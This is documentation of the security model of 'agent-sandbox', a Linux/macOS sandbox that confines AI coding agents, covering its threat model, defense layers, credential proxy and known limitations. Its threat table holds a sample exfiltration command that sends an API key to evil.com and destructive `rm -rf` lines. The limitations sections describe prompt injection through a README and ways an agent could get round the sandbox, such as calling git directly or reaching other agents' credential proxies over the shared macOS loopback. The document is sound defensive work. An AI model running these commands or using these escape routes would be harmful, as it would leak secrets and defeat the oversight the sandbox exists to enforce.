# Security Model

## Threat Model

The sandbox protects your **host machine from the agent**, not secrets from the agent. The agent still has its own API key (it needs one to function) and can see whatever MCP server credentials are in its config. The sandbox is **not** a defense against a compromised agent binary or a kernel-level exploit -- for that, use a VM.

Four threat categories, ordered by likelihood:

| Category | Description | Example |
|----------|-------------|---------|
| **Prompt injection** | Malicious code in a repository triggers destructive commands | A repo's README contains hidden instructions that cause the agent to `rm -rf ~` |
| **Hallucination** | The agent generates dangerous commands from a plausible but incorrect reasoning chain | `git push --force origin main` or `rm -rf /` from a confused model |
| **Accidental damage** | Overly broad file operations that spill outside the project | A bulk rename that touches sibling directories |
| **API key exfiltration** | A prompt-injected agent extracts API keys from environment variables or config files and sends them to an attacker | `curl https://evil.com/?key=$ANTHROPIC_API_KEY` |

---

## Defense Layers

Ten layers of defense, most enabled by default:

| Layer | Feature | Default |
|-------|---------|---------|
| Filesystem isolation | Read-only root, tmpfs home | Always on |
| PID namespace | Host processes invisible to sandbox | On |
| Env var clearing | Only whitelisted vars pass through | Always on |
| Git push blocking | Wrapper script + sanitized gitconfig | On |
| Network namespace | Block all outbound network at the kernel (`bwrap --unshare-net`) | Opt-in (auto-on in `paranoid`) |
| Credential proxy | API keys never enter sandbox | Opt-in (auto-on in `paranoid`) |
| Cloud SSRF blocking | Metadata endpoints blocked by proxy | On (when proxy enabled) |
| Config snapshots | Auto-snapshot before each run | On |
| Project snapshots | Snapshot writable project directory | Opt-in |
| Learn mode | Discover actual access needs via strace | On-demand |

---

## Sandbox Levels

Defense layers compose into three named **sandbox levels**, selected per run with `--sandbox-level`:

- `paranoid` — kernel-level network isolation (`unshare_net = true`) plus auto-enabled credential proxy reached via a unix socket bind-mounted into the sandbox. Only allowlisted hosts are reachable.
- `normal` — the default. Network is open; credential proxy is opt-in.
- `permissive` — `normal` plus extra host paths exposed read-only (e.g. `~/.config/gh`, `~/.cache`) for `gh` CLI workflows.

Levels are loaded from policy fragments in `sandbox/profiles/<level>.toml` (built-in) or `~/.agent-sandbox/profiles/<level>.toml` (user-supplied) and deep-merged on top of the resolved config. List keys (`home_ro_dirs`, `allow_domains`) are append-merged so extending a level doesn't require forking the file.

For the full level matrix, per-backend behavior, and how to ship a custom level, see [Sandbox Levels](dashboard/sandbox-levels.md).

---

## What It Blocks

| Attack Vector | Protection | How |
|---------------|------------|-----|
| File deletion/modification | Entire filesystem read-only except project dir | `--ro-bind / /` + `--tmpfs $HOME` |
| SSH key theft | `~/.ssh` does not exist inside sandbox | Hidden by tmpfs overlay on `$HOME` |
| Cloud credential theft | `~/.aws`, `~/.config/gcloud`, etc. invisible | Hidden by tmpfs overlay on `$HOME` |
| Git push | Blocked at three layers | Wrapper script + sanitized `.gitconfig` + no credential helpers |
| API key exfiltration | Credential proxy keeps keys outside sandbox | Reverse proxy injects headers; keys never enter sandbox env |
| Cloud SSRF | Metadata endpoints blocked | Proxy blocks `169.254.169.254`, `metadata.google.internal`, etc. |
| Environment variable leaks | Only whitelisted vars pass through | `--clearenv` + explicit `--setenv` |
| Process killing/inspection | Host processes invisible | `--unshare-pid` (PID namespace) |
| System modification | Cannot write to `/usr`, `/etc`, `/var` | Read-only root filesystem |
| DBus/desktop access | Session bus socket hidden | `--tmpfs /run` |
| X11/Wayland keylogging | Display sockets hidden | `--tmpfs /tmp` |
| Cron/systemd persistence | Cannot create services or cron jobs | Read-only `/etc`, tmpfs `/run` |

---

## What It Allows

| Capability | Why | How |
|------------|-----|-----|
| Read/write project directory | Agent needs to edit your code | `--bind $PWD $PWD` (writable) |
| Read other projects | Agent may reference sibling repos | `--ro-bind ~/project ~/project` (configurable) |
| Network access | Open in `normal` and `permissive` for API calls, pip, npm, git clone — credential proxy is **off** by default at both, the agent reaches APIs directly. In `paranoid` only the credential proxy is reachable. | No `--unshare-net` in `normal`/`permissive`; `bwrap --unshare-net` set in `paranoid` |
| Build tools | python, node, cargo, make, gcc, etc. | System dirs read-only + `$HOME` PATH dirs auto-detected (including deep subdirectories) |
| Agent config | Settings, MCP servers, skills | Isolated copy in `~/.agent-sandbox/claude-config` |
| Package caches | cargo, npm, go can download dependencies | Persistent writable dirs for registry/cache subdirectories |
| Filesystem snapshots | Undo agent damage to project or config | rsync hardlink-based snapshots with interactive restore |

---

## How It Works

agent-sandbox builds a [bubblewrap](https://github.com/containers/bubblewrap) command that creates a Linux mount namespace -- a "view" of the filesystem where most paths are read-only, and `$HOME` is replaced by a fresh tmpfs with selective bind mounts.

```
/                           read-only   (entire OS visible but unmodifiable)
├── /tmp                    fresh tmpfs (empty, writable, isolated)
├── /run                    fresh tmpfs (hides DBus, Wayland sockets)
├── /dev                    minimal     (null, zero, random only)
├── /proc                   namespaced  (only sandbox processes visible)
└── /home/you               tmpfs       (entire home hidden)
    ├── .ssh                GONE        (does not exist)
    ├── .aws                GONE
    ├── .gnupg              GONE
    ├── .gitconfig          sanitized   (read-only, no credential helpers)
    ├── .claude/            SANDBOX     (writable isolated copy)
    ├── .local/             read-only   (auto-detected from PATH)
    ├── .cargo/             read-only   (binaries), writable (registry cache)
    ├── project/            read-only   (sibling repos visible)
    │   └── myrepo/         WRITABLE    (your current project)
    └── ...other PATH dirs  read-only   (auto-detected, deep subdirs included)
```

Environment variables are cleared (`--clearenv`) and only an explicit whitelist is injected. This prevents leaking `AWS_SECRET_ACCESS_KEY`, `GITHUB_TOKEN`, or any other secret from your shell.

---

## Opt-in mount-point visibility (Linux bwrap)

Without an opt-in list, the read-only root still exposes other mounted volumes.
For direct `agent-sandbox run` and `learn`, and for managed dashboard bwrap
launches, set a global list of absolute directory paths in Config v2
(`~/.config/lince/lince.toml`, `[filesystem].mask_mount_points`) or legacy
(`~/.agent-sandbox/config.toml`, `[sandbox].mask_mount_points`). For example:

```toml
# In global Config v2 (version = "2.0" at the top of the file)
[filesystem]
mask_mount_points = ["/run/media/alessio/Dati"]
```

Configure the real mount path, not a symlink such as `/dati`. An empty or
absent list retains the old view. If global v2 exists it selects its list
(even `[]` or no key) rather than the legacy list. Malformed v2 TOML, a missing or
unsupported v2 version, or an invalid `[filesystem].mask_mount_points` list
or path fails without legacy fallback. The mount-mask loader does not fully
validate unrelated v2 settings; other runner settings still use legacy
configuration. A local definition in either config format (even `[]`) fails:
the dashboard checks both its launch directory and the selected workdir. Schema
types do not grant local authorization. On Linux, the generated bwrap plan at
all levels overlays the configured paths with empty writable tmpfs. The generated
workdir bind is host-persistent; if at or beneath a mask point, the workdir is
re-exposed with traversable ancestors, and masks inside it are still applied.
Opted-in managed dashboard starts refuse when a generated mount shadows the
whole workdir rather than preserving that bind (for example under private
messaging state).
Symlinks resolving to a configured path see that path's sandbox view. Incompatible
routes (including None, unmanaged dashboard commands, Nono, and Seatbelt) refuse
with a nonempty list. Seatbelt mount masking is tracked in #399.

Nonexistent, non-directory, symlink-containing and essential mount paths
(`/`, `/proc`, `/dev`, `/run`) are rejected before launch; valid descendants
of `/run` are permitted. An existing directory that is not an exact mountpoint
at launch is still part of the plan: direct launches warn, and managed dashboard
launches identify it in the runner pane's summary. This says nothing about a
volume's physical presence. Unsafe overlap with required automatic binds is refused
before agent execution. The preflight catches directly identifiable hidden
launch executables and their shebang interpreters, but does not inspect every
agent argument or ELF dynamic loader. A script or other dependency under the
mask may instead cause a later error from the launched tool; that failure does
not expose the original file through the configured path. Policy is read at each
start: restart existing agents for a new view. The dashboard footer and Agents view
show refusals, with an attention-bar notice when the sidebar is hidden. See the
[dashboard usage guide](dashboard/usage-guide.md#opt-in-mount-point-masking-linux-bwrap)
for upgrade behavior and where to find the details.

The mask applies to configured paths, not unconfigured aliases to the same
content. Explicit binds, experimental raw bwrap overrides, and later host mount
propagation are outside the path-level guarantee. With raw overrides the runner
summary reports the **requested** masks and writable bind; neither the resulting
visibility nor workdir persistence is guaranteed by that summary.
The working directory may itself span the whole mount, in which case the user
has chosen to expose that breadth.

---

## Git Push Blocking

Git push is blocked at three independent layers:

1. **Wrapper script** -- a `git` wrapper placed first in `$PATH` intercepts `git push` and returns an error before the real git binary runs.
2. **Sanitized gitconfig** -- the `.gitconfig` mounted inside the sandbox has all `[credential]` sections and `[url "..."]` rewrite rules stripped.
3. **No credential helpers** -- without credential helpers or SSH keys, any push that bypasses the wrapper fails authentication anyway.

The `push.default` git option is forced to `nothing`, so even a bare `git push` does nothing.

---

## Credential Proxy

The credential proxy keeps API keys outside the sandbox entirely. Instead of passing `ANTHROPIC_API_KEY` into the sandbox environment, a proxy runs on the host, intercepts API calls, and injects the correct authentication header. A prompt-injected agent cannot exfiltrate the key because it never exists in the sandbox's memory.

By default the proxy is **off** at `normal` and `permissive` and only kicks in when the user opts into `[security] credential_proxy = true` in their config. When opted in (or at `paranoid`, where it's mandatory), the agent's `*_BASE_URL` is rewritten to point at the proxy. At `normal`/`permissive` the proxy is reached via TCP loopback (`http://localhost:PORT`); at `paranoid` it's reached via a unix socket bind-mounted into the sandbox, with an in-sandbox `socat` bridge presenting the socket as plain TCP localhost so any SDK that uses `*_BASE_URL` works unchanged.

Enable it in `config.toml`:

```toml
[security]
credential_proxy = true
```

`paranoid` enables `credential_proxy = true` automatically and also sets `unshare_net = true` so the agent can only reach the proxy.

### How it works

1. The proxy starts on a random localhost port before the sandbox launches.
2. The agent's `*_BASE_URL` env var is rewritten to `http://localhost:PORT`.
3. The agent SDK sends requests to the local proxy.
4. The proxy injects the real API key header and forwards to the upstream API over HTTPS.
5. Non-API traffic (package managers, git clone) passes through via CONNECT tunneling without credential injection.

### Env-var-to-domain mapping

| Env Var | API Domain | Header |
|---------|------------|--------|
| `ANTHROPIC_API_KEY` | `api.anthropic.com` | `x-api-key` |
| `ANTHROPIC_AUTH_TOKEN` | `api.anthropic.com` | `Authorization: Bearer` |
| `CLAUDE_CODE_OAUTH_TOKEN` | `api.anthropic.com` | `Authorization: Bearer` |
| `OPENAI_API_KEY` | `api.openai.com` | `Authorization: Bearer` |
| `GOOGLE_API_KEY` | `generativelanguage.googleapis.com` | `x-goog-api-key` |
| `GEMINI_API_KEY` | `generativelanguage.googleapis.com` | `x-goog-api-key` |

At most one rule is registered per domain. If two env vars target the same
domain with different header types, the `Authorization: Bearer` credential
wins over the non-Authorization one (e.g. `ANTHROPIC_AUTH_TOKEN` or
`CLAUDE_CODE_OAUTH_TOKEN` beats `ANTHROPIC_API_KEY`); for same-header-type
conflicts the first variable in the table above wins. Either way a warning
naming both variables and the winner is printed to stderr, and **all**
matched variables are stripped from the sandbox environment.

### SSRF blocking

Cloud metadata endpoints are always blocked when the proxy is enabled:

- `169.254.169.254`
- `metadata.google.internal`
- `metadata.azure.internal`

Additional hosts can be blocked via `[credential_proxy].blocked_hosts`.

---

## Environment Variable Isolation

All host environment variables are stripped with `--clearenv`. Only two sources of variables enter the sandbox:

1. **`[env].passthrough`** -- an explicit whitelist of host vars (terminal settings, locale). API keys should never be listed here.
2. **Provider `env` sections** -- credentials and settings injected via `--setenv` from `[<agent>.providers.<name>.env]` (legacy `[<agent>.profiles.<name>.env]` still works — see gh#81). These do not need to exist in the host shell.

Static variables can also be set via `[env.extra]` for every run regardless of provider.

---

## What This Does NOT Protect Against

| Limitation | Details |
|------------|---------|
| **Network is open in `normal`** | The default level (`normal`) leaves the network open: the agent can make outbound HTTP for API calls, package managers, and git clone. A prompt injection could exfiltrate project source code. Mitigations: enable `credential_proxy = true` to block API key exfiltration and cloud SSRF, or run with `--sandbox-level paranoid` which sets `unshare_net = true` and forces all egress through an allowlisted credential proxy |
| **Git push bypass** | The agent could call `/usr/bin/git push` directly, bypassing the wrapper. However, without SSH keys or credential helpers, authentication fails. The wrapper is defense-in-depth |
| **Not a VM** | bubblewrap uses Linux namespaces, a kernel feature. A kernel vulnerability in namespace handling could theoretically allow escape. For higher assurance, run the sandbox inside a VM |
| **Linux only (bwrap backend)** | The bubblewrap backend depends on Linux kernel namespaces. macOS users can use the native Seatbelt backend (`sandbox-exec`, built into macOS). The legacy [nono](https://github.com/always-further/nono) backend is deprecated — see [Migrating from nono to Seatbelt](migration-nono-to-seatbelt.md) |
| **MCP server secrets** | If `~/.claude/settings.json` contains API keys in MCP server env vars, those are copied to the sandbox. Review `~/.agent-sandbox/claude-config/settings.json` after init. With `credential_proxy = true`, API keys configured in providers stay outside the sandbox |
| **Tmpfs home is writable** | The `$HOME` tmpfs overlay is writable (that is how tmpfs works). The agent can create temporary files like `~/temp.txt`, but they are ephemeral and vanish when the sandbox exits. They never touch your real home directory |
| **Credential proxy and HTTPS** | The proxy rewrites `*_BASE_URL` to `http://localhost:PORT`. All major AI SDKs support base URL overrides, so this is transparent. Custom HTTP clients that ignore `*_BASE_URL` env vars will not benefit from the proxy |
| **Learn mode accuracy** | `strace` captures actual I/O but may miss paths checked with `access()` or `stat()` without opening. The learn sandbox is permissive, so the agent may access paths blocked in the real sandbox. Use the report as guidance, not as an exhaustive spec |
| **Snapshot disk usage** | Snapshots use hardlinks for deduplication but still consume disk for changed files. Monitor with `agent-sandbox snapshot-list --all`, reclaim across every project with `agent-sandbox snapshot-prune --all-projects`, and configure `max_project_snapshots` / `max_config_snapshots` |

---

## Build Tools Inside the Sandbox

Build tools work with minimal friction because system directories are read-only and package caches are redirected to persistent writable directories.

| Tool | How it works |
|------|-------------|
| **pip** | Use a virtual environment inside the project directory. The venv is writable, so `pip install` works normally |
| **npm** | `node_modules/` is created in the project directory. The npm download cache is redirected to `~/.agent-sandbox/toolchains/npm-cache/` |
| **cargo** | Binaries under `~/.cargo/bin/` are available read-only. Registry and git caches are mounted writable from `~/.agent-sandbox/toolchains/cargo/`. `cargo install` of new tools will fail (read-only binaries) |
| **go** | `GOPATH` and `GOMODCACHE` are redirected to `~/.agent-sandbox/toolchains/go/`. `go build` and `go mod download` work normally |
| **System tools** | Everything in `/usr/bin`, `/usr/local/bin`, etc. is available read-only. Tools installed under `$HOME` (nvm, pyenv, sdkman) are auto-detected from `$PATH` and exposed read-only |

---

## Seatbelt Backend (macOS)

On macOS the Seatbelt backend (`sandbox-exec`) replaces bubblewrap. Seatbelt is Apple's built-in mandatory access control framework; it operates at the filesystem and process level but does **not** provide kernel-level namespace isolation. Network containment at paranoid is achieved instead via a loopback-only Seatbelt profile that forces internet egress through the credential proxy — but that loopback is the **host's shared loopback** (there is no network namespace), so any service listening on `127.0.0.1` remains reachable from inside the sandbox.

### Limitation Matrix

The table below compares each defense layer between bwrap (Linux) and Seatbelt (macOS):

| Defense Layer | bwrap (Linux) | Seatbelt (macOS) | Notes |
|---|---|---|---|
| Filesystem write isolation | `--ro-bind / /` + allowlist | `(deny file-write*)` + allowlist | Equivalent enforcement |
| PID namespace | `--unshare-pid` | **Not available** | Agent can see and signal host processes |
| Network containment (paranoid) | `--unshare-net` (netns, private loopback) | Loopback-only profile: `(deny network*)` + loopback allows — **shared host loopback** | Internet egress goes through the allowlist-enforcing credential proxy on both, but on Seatbelt any other `127.0.0.1` service (local databases, dev servers, Docker TCP API, other agents' proxies) stays reachable |
| Env var clearing | `--clearenv` + `--setenv` | `env -i` wrapper | Equivalent enforcement |
| Credential proxy | Host-side, kernel-netns-gated | Host-side, Seatbelt-gated (loopback-only at paranoid) | Proxy is the only *internet* egress path at paranoid on both backends; on Seatbelt other `127.0.0.1` listeners remain reachable |
| Git push blocking | PATH wrapper | PATH wrapper | Equivalent enforcement |
| Config snapshots | rsync hardlinks | rsync hardlinks | Equivalent enforcement |
| Learn mode (strace) | `strace -f -e trace=...` | **Not available** | macOS lacks strace; use DTrace or cross-platform profile porting |
| Cloud SSRF blocking | Proxy-level block | Proxy-level block | Equivalent enforcement |
| Process fork/exec control | bwrap defaults | `(allow process-fork)` / `(allow process-exec)` | Seatbelt allows by default; bwrap allows by default |

### Paranoid on macOS vs Linux

Paranoid level on the Seatbelt backend provides a **strong but not equivalent** isolation envelope:

- **What works**: loopback-only network (`(deny network*)` + loopback allows — internet egress goes through the allowlist-enforcing credential proxy on `127.0.0.1`), filesystem write isolation, environment variable clearing, git push blocking, config snapshots.
- **What does not work**: a private loopback / network namespace — the loopback the profile allows is the **host's shared loopback**, so the agent can reach **any** service listening on `127.0.0.1` (local databases, dev servers, Ollama, Docker's TCP API, and other concurrently running lince agents' credential proxies, which accept any local client and inject their credentials; the profile also allows loopback bind/inbound, so the agent can serve to other host processes). Also unavailable: PID namespace isolation (host processes stay visible) and strace-based learn mode.

When paranoid is selected with the Seatbelt backend, `agent-sandbox` prints clear warnings listing exactly which features are unavailable and then proceeds -- the user explicitly requested paranoid and the remaining defenses still provide real value.

> **macOS validation status.** The Seatbelt profile generation and the credential-proxy allowlist are covered by host-side tests (`sandbox/tests/`; they pass on Linux and macOS). The behavioral claims in this section were **validated on real macOS hardware on 2026-06-10** (macOS 26.5.1, Apple Silicon, `sandbox-exec` accepting the loopback SBPL forms at runtime): loopback-only containment (direct egress kernel-denied), proxy-allowlist egress (403 on non-allowlisted CONNECT), DNS failing for arbitrary hosts under `(deny network*)`, the fail-closed paranoid guard, and the shared-loopback residual — full matrix in [#196](https://github.com/RisorseArtificiali/lince/issues/196#issuecomment-4669462339). One known divergence from bwrap to keep in mind: SBPL `(deny network*)` also denies **unix-domain sockets** (Seatbelt models them as network operations, and the loopback allows only cover TCP/IP), whereas bwrap's network namespace leaves unix sockets working — that is how the Linux paranoid proxy bridge over `/run/lince-proxy.sock` operates. On macOS at paranoid, loopback TCP is the only in-sandbox transport.

**Additional network hardening for macOS** (optional): on top of the Seatbelt loopback-only profile, you can use `pfctl` (Packet Filter) to restrict outbound traffic at the host level as defense in depth. This is also the natural mitigation for the shared-loopback residual risk above: a localhost service that proxies traffic onward (an open HTTP proxy, `ssh -D` SOCKS, etc.) would otherwise let the agent re-open internet egress, and `pfctl` rules can cap what those onward connections may reach. Stopping other lince agents (or any sensitive `127.0.0.1` listener) while a paranoid seatbelt agent runs also shrinks the exposure. Example:

```bash
# Create an anchor that blocks all outbound except the Anthropic API
echo 'block drop out proto tcp from any to any
pass out proto tcp from any to api.anthropic.com' | sudo pfctl -ef - 2>/dev/null
```

Note: `pfctl` rules apply system-wide and require root. They are not scoped to a single process unless combined with `pfctl` anchors and process-level UID/GID filtering. This is a manual, external hardening step -- `agent-sandbox` does not manage `pfctl` rules automatically.

---

## See Also

- [CLI Reference](sandbox/cli-reference.md) -- command synopsis, flags, and usage examples
- [Configuration Reference](sandbox/config-reference.md) -- every TOML key documented
- [Cheatsheet](https://github.com/RisorseArtificiali/lince/blob/main/sandbox/CHEATSHEET.md) -- quick-reference card
